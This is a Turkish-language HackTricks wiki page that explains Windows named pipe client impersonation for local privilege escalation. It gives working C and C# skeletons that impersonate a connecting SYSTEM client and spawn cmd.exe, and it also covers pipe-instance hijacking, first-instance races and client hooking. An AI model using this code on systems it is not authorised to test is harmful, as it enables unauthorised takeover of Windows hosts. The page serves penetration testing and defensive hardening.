# <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Adlandırılmış Boru İstemcisinin Kimliğine Bürünme

{{#include ../../banners/hacktricks-training.md}}

Adlandırılmış kanal istemcisi taklidi, adlandırılmış kanal sunucusundaki bir iş parçacığının kendisine bağlanan istemcinin güvenlik bağlamını devralmasını sağlayan yerel bir ayrıcalık yükseltme ilkelidir. Uygulamada, SeImpersonatePrivilege ile kod çalıştırabilen bir saldırgan, ayrıcalıklı bir istemciyi (ör. bir SYSTEM hizmetini) saldırganın denetimindeki bir kanala bağlanmaya ve ImpersonateNamedPipeClient çağrısını yapmaya zorlayabilir; elde edilen belirteci bir birincil belirteç olarak çoğaltabilir ve istemci olarak (genellikle NT AUTHORITY\SYSTEM) bir işlem başlatabilir.<sup>[[2]](#references)</sup>

Bu sayfa temel tekniğe odaklanır. SYSTEM'i kanalınıza bağlanmaya zorlayan uçtan uca istismar zincirleri için aşağıda referans verilen Potato ailesi sayfalarına bakın.

## <span class="translation-source-anchor" id="tldr"></span>Kısaca
- Adlandırılmış bir kanal oluşturun: \\.\pipe\<random> ve bağlantı bekleyin.
- Ayrıcalıklı bir bileşenin (spooler/DCOM/EFSRPC vb.) kanala bağlanmasını sağlayın.
- Kanaldan en az bir ileti okuyun, ardından ImpersonateNamedPipeClient çağrısını yapın.
- Geçerli iş parçacığından taklit belirtecini açın, DuplicateTokenEx(TokenPrimary) çağrısıyla çoğaltın ve bir SYSTEM işlemi başlatmak için CreateProcessWithTokenW/CreateProcessAsUser kullanın.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements-and-key-apis"></span>Gereksinimler ve temel API'ler
- Çağıran işlem/iş parçacığı için genellikle gereken ayrıcalıklar:
  - Bağlanan istemciyi başarıyla taklit etmek ve CreateProcessWithTokenW kullanmak için SeImpersonatePrivilege.
  - Alternatif olarak, SYSTEM'i taklit ettikten sonra CreateProcessAsUser kullanabilirsiniz; bu, SeAssignPrimaryTokenPrivilege ve SeIncreaseQuotaPrivilege gerektirebilir (SYSTEM'i taklit ederken bu ayrıcalıklar sağlanır).
- Kullanılan temel API'ler:<sup>[[1]](#references)[[4]](#references)</sup>
  - Adlandırılmış Kanal Oluştur / Adlandırılmış Kanala Bağlan
  - ReadFile/WriteFile (taklit işleminden önce en az bir ileti okunmalıdır)
  - ImpersonateNamedPipeClient ve RevertToSelf
  - İş Parçacığı Belirteci Aç, Belirteci ÇoğaltEx(BirincilBelirteç)
  - CreateProcessWithTokenW veya CreateProcessAsUser
- Taklit düzeyi: Yerel olarak işe yarar eylemler gerçekleştirmek için istemcinin SecurityImpersonation düzeyine izin vermesi gerekir (birçok yerel RPC/adlandırılmış kanal istemcisinde varsayılan budur). İstemciler, kanalı açarken SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION kullanarak bu düzeyi düşürebilir.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="minimal-win32-workflow-c"></span>En yalın Win32 iş akışı (C)
```c
// Minimal skeleton (no error handling hardening for brevity)
#include <windows.h>
#include <stdio.h>

int main(void) {
    LPCSTR pipe = "\\\\.\\pipe\\evil";
    HANDLE hPipe = CreateNamedPipeA(
        pipe,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
        1, 0, 0, 0, NULL);

    if (hPipe == INVALID_HANDLE_VALUE) return 1;

    // Wait for privileged client to connect (see Triggers section)
    if (!ConnectNamedPipe(hPipe, NULL)) return 2;

    // Read at least one message before impersonation
    char buf[4]; DWORD rb = 0; ReadFile(hPipe, buf, sizeof(buf), &rb, NULL);

    // Impersonate the last message sender
    if (!ImpersonateNamedPipeClient(hPipe)) return 3; // ERROR_CANNOT_IMPERSONATE==1368

    // Extract and duplicate the impersonation token into a primary token
    HANDLE impTok = NULL, priTok = NULL;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &impTok)) return 4;
    if (!DuplicateTokenEx(impTok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &priTok)) return 5;

    // Spawn as the client (often SYSTEM). CreateProcessWithTokenW requires SeImpersonatePrivilege.
    STARTUPINFOW si = { .cb = sizeof(si) }; PROCESS_INFORMATION pi = {0};
    if (!CreateProcessWithTokenW(priTok, LOGON_NETCREDENTIALS_ONLY,
                                 L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                                 0, NULL, NULL, &si, &pi)) {
        // Fallback: CreateProcessAsUser after you already impersonated SYSTEM
        CreateProcessAsUserW(priTok, L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                             NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    }

    RevertToSelf(); // Restore original context
    return 0;
}
```
Notes:
- ImpersonateNamedPipeClient ERROR_CANNOT_IMPERSONATE (1368) döndürürse önce kanaldan okuduğunuzdan ve istemcinin taklit düzeyini Identification ile kısıtlamadığından emin olun.
- İşlem oluşturma için uygun bir birincil belirteç oluşturmak üzere SecurityImpersonation ve TokenPrimary ile DuplicateTokenEx kullanmayı tercih edin.

## <span class="translation-source-anchor" id="net-quick-example"></span>.NET için hızlı örnek
.NET'te NamedPipeServerStream, RunAsClient aracılığıyla kimliğe bürünme işlemi yapabilir. Kimliğe büründükten sonra iş parçacığı belirtecini çoğaltın ve bir işlem oluşturun.
```csharp
using System; using System.IO.Pipes; using System.Runtime.InteropServices; using System.Diagnostics;
class P {
  [DllImport("advapi32", SetLastError=true)] static extern bool OpenThreadToken(IntPtr t, uint a, bool o, out IntPtr h);
  [DllImport("advapi32", SetLastError=true)] static extern bool DuplicateTokenEx(IntPtr e, uint a, IntPtr sd, int il, int tt, out IntPtr p);
  [DllImport("advapi32", SetLastError=true, CharSet=CharSet.Unicode)] static extern bool CreateProcessWithTokenW(IntPtr hTok, int f, string app, string cmd, int c, IntPtr env, string cwd, ref ProcessStartInfo si, out Process pi);
  static void Main(){
    using var s = new NamedPipeServerStream("evil", PipeDirection.InOut, 1);
    s.WaitForConnection();
    // Ensure client sent something so the token is available
    s.RunAsClient(() => {
      IntPtr t; if(!OpenThreadToken(Process.GetCurrentProcess().Handle, 0xF01FF, false, out t)) return; // TOKEN_ALL_ACCESS
      IntPtr p; if(!DuplicateTokenEx(t, 0xF01FF, IntPtr.Zero, 2, 1, out p)) return; // SecurityImpersonation, TokenPrimary
      var psi = new ProcessStartInfo("C\\Windows\\System32\\cmd.exe");
      Process pi; CreateProcessWithTokenW(p, 2, null, null, 0, IntPtr.Zero, null, ref psi, out pi);
    });
  }
}
```

## <span class="translation-source-anchor" id="common-triggerscoercions-to-get-system-to-your-pipe"></span>SYSTEM'i kanalınıza bağlatmak için kullanılan yaygın tetikleyiciler/zorlama yöntemleri
Bu teknikler, ayrıcalıklı hizmetlerin adlandırılmış kanalınıza bağlanmasını sağlayarak onların kimliğine bürünmenize olanak tanır:
- Print Spooler RPC tetikleyicisi (PrintSpoofer)
- DCOM etkinleştirme/NTLM yansıtma varyantları (RoguePotato/JuicyPotato[NG], GodPotato)
- EFSRPC kanalları (EfsPotato/SharpEfsPotato)

Ayrıntılı kullanım ve uyumluluk bilgileri için buraya bakın:

-
{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}
-
{{#ref}}
juicypotato.md
{{#endref}}

Bir hizmet tetikleyicisi aracılığıyla SYSTEM olarak işlem başlatmak için kanalın nasıl oluşturulacağını ve kimliğe nasıl bürünüleceğini gösteren eksiksiz bir örneğe ihtiyacınız varsa şuraya bakın:

-
{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}
-
{{#ref}}
service-triggers.md
{{#endref}}

## <span class="translation-source-anchor" id="named-pipe-ipc-abuse--mitm-acls-first-instance-races-client-hooking"></span>Adlandırılmış Kanal IPC'sinin Kötüye Kullanımı ve MITM (ACL'ler, İlk Örnek Yarışları, İstemci Kancalama)

Ayrıcalıklı bir hizmetle düşük ayrıcalıklı bir işlem `\\.\pipe\...` üzerinden iletişim kurduğunda, kanalı diğer tüm güvenilmeyen IPC sınırları gibi değerlendirin. Klasik sunucu tarafı kimliğe bürünme yöntemlerinin yanı sıra, zayıf kanal ACL'leri, güvenli olmayan oluşturma bayrakları ve istemci tarafındaki güven kararlarının tümü yerel ayrıcalık yükseltme yöntemlerine dönüşebilir.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-candidate-pipes-first"></span>Önce aday kanalları listeleyin
- PowerShell'den kanalları hızlıca listeleyin: `Get-ChildItem \\.\pipe\`
- Sysinternals `pipelist64.exe`, örnek sayılarını ve tek örnekli kanalları belirlemek için kullanışlıdır.
- Özellikle yardımcı programlar, güncelleyiciler, başlatıcılar ve kullanıcı arayüzü aracıları olmak üzere `SYSTEM` olarak çalışan hizmetlerin kullandığı adlara öncelik verin.

### <span class="translation-source-anchor" id="mitm-via-permissive-dacls-and-extra-pipe-instances"></span>Gevşek DACL'ler ve ek kanal örnekleri aracılığıyla MITM
- Ayrıcalıklı bir sunucuyla iletişim kurabilen herhangi bir işlem, protokolünü zaten bulanıklaştırabilir ve ayrıcalıklı fiilleri araştırabilir.<sup>[[7]](#references)</sup>
- Daha ilginç olan durum, DACL'nin kanal nesnesinde `FILE_GENERIC_WRITE`/`GENERIC_WRITE` izni vermesidir. Adlandırılmış kanallarda bu izin dolaylı olarak `FILE_CREATE_PIPE_INSTANCE` iznini de içerir (`FILE_APPEND_DATA` aynı biti paylaşır); böylece bir saldırgan aynı adla başka bir sunucu örneği oluşturabilir.
- Örnekler FIFO sırasına göre eşleştirildiğinden, saldırganın oluşturduğu örneklerle meşru örnekler iç içe geçebilir: `CreateNamedPipe` ile sahte bir örnek oluşturun, ardından `CreateFile` ile aynı kanal adını açın ve gerçek bir istemcinin sahte sunucu örneğine bağlanmasını bekleyin.
- Sonuç: özgün sunucu işleminin denetimini ele almaya gerek kalmadan ayrıcalıklı IPC'yi gözlemleyin, değiştirin, aktarın veya eşzamanlamasını bozun.

### <span class="translation-source-anchor" id="first-instance-race-on-pipe-security-descriptors"></span>Kanal güvenlik tanımlayıcılarında ilk örnek yarışı
- `lpSecurityAttributes`, yalnızca bir kanal adının ilk örneği oluşturulduğunda DACL'yi tanımlar.<sup>[[4]](#references)[[7]](#references)</sup>
- Ayrıcalıklı bir hizmet geç başlarsa ve `FILE_FLAG_FIRST_PIPE_INSTANCE` kullanmıyorsa, saldırgan kanal adını gevşek bir DACL ile önceden oluşturabilir; ardından hizmetin, saldırganın seçtiği güvenlik bağlamında sonraki örnekleri oluşturmasını sağlayabilir.
- Bu, hizmetin başlatılmasını bir yarış koşuluna dönüştürür: ilk örneği ele geçirin, ardından zayıflatılmış ACL’yi kullanarak sonraki istemcilere bağlanın veya araya girin (MITM).
- Savunmacılar için önlem ve saldırganlar için önemli bir inceleme noktası: `CreateNamedPipe(..., dwOpenMode, ...)` çağrısının `FILE_FLAG_FIRST_PIPE_INSTANCE` içerip içermediğini kontrol edin. İçermiyorsa hizmet başlamadan önce boruyu oluşturmayı deneyin.

### <span class="translation-source-anchor" id="pidsignature-checks-are-hardening-not-a-boundary"></span>PID/imza kontrolleri bir sınır değil, sağlamlaştırma önlemidir
- Bazı ürünler, bağlanan istemcinin `GetNamedPipeClientProcessId` değerini, işlem görüntüsü yolunu veya Authenticode imzalayanını denetleyerek erişimi kısıtlamaya çalışır.<sup>[[7]](#references)</sup>
- Bu yalnızca meşru istemciye kod enjekte edene kadar işe yarar: güvenilen işlemin içine girdikten sonra sunucunun beklediği PID/görüntü/imza bağlamının aynısını devralırsınız.
- Masaüstü bileşenleri ayrılmış uygulamalarda, düşük ayrıcalıklı kullanıcı arayüzü/yardımcı sürece araç yerleştirmek çoğu zaman doğrudan `SYSTEM` hizmetine saldırmaktan daha kolaydır.

### <span class="translation-source-anchor" id="hook-the-client-according-to-its-io-model"></span>İstemciyi G/Ç modeline göre kancalayın
- Eşzamanlı G/Ç: sistem çağrısı arabelleği kullanmadan önce `NtWriteFile` çağrısını yakalayın; döndükten sonra `NtReadFile` çağrısını inceleyin/değiştirin.<sup>[[7]](#references)</sup>
- Örtüşen G/Ç: `NtReadFile` içinde görülen `OVERLAPPED`/`IoStatusBlock` değerini saklayın; ardından `GetOverlappedResult` tamamlandığında veya ilgili bekleme sona erdiğinde arabelleği inceleyin.
- Tamamlama bağlantı noktaları: `GetQueuedCompletionStatus` çağrısı `NtRemoveIoCompletion` işlevine ulaşır; döndürülen `ApcContext`, ilk okumada kullanılan `OVERLAPPED` yapısına geri bağlanır. Bu, artık doldurulmuş arabelleği bulmak için doğru dayanak noktasıdır.
- Tamamlama yordamları (`ReadFileEx`): tamamlama geri çağrısı bir APC olarak iletilir. Dönen verileri kurcalamak veya yapay yanıtlar enjekte etmek istiyorsanız gerçek tamamlama yordamını kancalayın; özel enjeksiyon için de yordamın beklediği 3 bağımsız değişkeni yeniden oluşturan, tek bağımsız değişkenli bir `QueueUserAPC` dağıtıcısı kullanın.<sup>[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="tooling-notes"></span>Araçlarla ilgili notlar
- [pipetap](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/), adlandırılmış boru trafiğini enjekte edilmiş bir yardımcı DLL üzerinden vekil olarak iletir ve düzenleme/yeniden oynatma için Burp benzeri bir iş akışı sunar.<sup>[[6]](#references)</sup>
- [thats_no_pipe](https://github.com/synacktiv/thats_no_pipe), Frida tabanlı bir yaklaşım benimser ve `NtReadFile`/`NtWriteFile` ile yukarıdaki eşzamansız/tamamlama dayanaklarını kancalamaya odaklanır; ardından trafiği WebSocket destekli bir düzenleme iş akışına iletir.<sup>[[7]](#references)[[8]](#references)</sup>

```bash
pip install pipetap
```

```python
import pipetap
client = pipetap.Client(("127.0.0.1", 47001))
client.write(b"OP\x00\x01...")
```

### <span class="translation-source-anchor" id="operational-considerations"></span>Operasyonel hususlar
- Adlandırılmış boruların gecikmesi düşüktür; arabellekleri düzenlerken uzun süre beklemek kırılgan hizmetlerde kilitlenmeye yol açabilir.<sup>[[7]](#references)</sup>
- Örtüşen G/Ç/tamamlama bağlantı noktası/APC kullanan istemciler, basit `ReadFile`/`WriteFile` saptırmalarından farklı kancalar gerektirir.
- Güvenilen istemciye kod enjekte etmek iz bırakır ve genellikle istismar geliştirme, protokol tersine mühendisliği veya yerel laboratuvarda bulanıklaştırma testleri için saklanmalıdır.

## <span class="translation-source-anchor" id="troubleshooting-and-gotchas"></span>Sorun giderme ve dikkat edilmesi gerekenler
- ImpersonateNamedPipeClient çağrısından önce borudan en az bir ileti okumalısınız; aksi takdirde ERROR_CANNOT_IMPERSONATE (1368) hatasını alırsınız.<sup>[[1]](#references)</sup>
- İstemci SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION ile bağlanırsa sunucu tam olarak kimliğine bürünemez; GetTokenInformation(TokenImpersonationLevel) aracılığıyla belirtecin kimliğe bürünme düzeyini denetleyin.<sup>[[3]](#references)</sup>
- CreateProcessWithTokenW, çağıran işlemde SeImpersonatePrivilege gerektirir. Bu çağrı ERROR_PRIVILEGE_NOT_HELD (1314) hatasıyla başarısız olursa, SYSTEM kimliğine büründükten sonra CreateProcessAsUser kullanın.
- Boru güvenliğini sıkılaştırıyorsanız, güvenlik tanımlayıcısının hedef hizmetin bağlanmasına izin verdiğinden emin olun; varsayılan olarak \\.\pipe altındaki borulara sunucunun DACL’sine göre erişilebilir.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Windows: ImpersonateNamedPipeClient belgeleri](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient)
- [2] [ired.team: Windows adlandırılmış kanallarıyla ayrıcalık yükseltme](https://ired.team/offensive-security/privilege-escalation/windows-namedpipes-privilege-escalation)
- [3] [Microsoft: Adlandırılmış Kanal Güvenliği ve Erişim Hakları](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-security-and-access-rights)
- [4] [Microsoft: CreateNamedPipe işlevi](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea)
- [5] [Microsoft: Tamamlama Rutinlerini Kullanan Adlandırılmış Kanal Sunucusu](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-server-using-completion-routines)
- [6] [pipetap – Windows adlandırılmış kanal proxy aracı](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)
- [7] [Synacktiv: Windows Adlandırılmış Kanallarına Kanca Atma](https://www.synacktiv.com/en/publications/hooking-windows-named-pipes.html)
- [8] [Synacktiv: thats_no_pipe](https://github.com/synacktiv/thats_no_pipe)

{{#include ../../banners/hacktricks-training.md}}
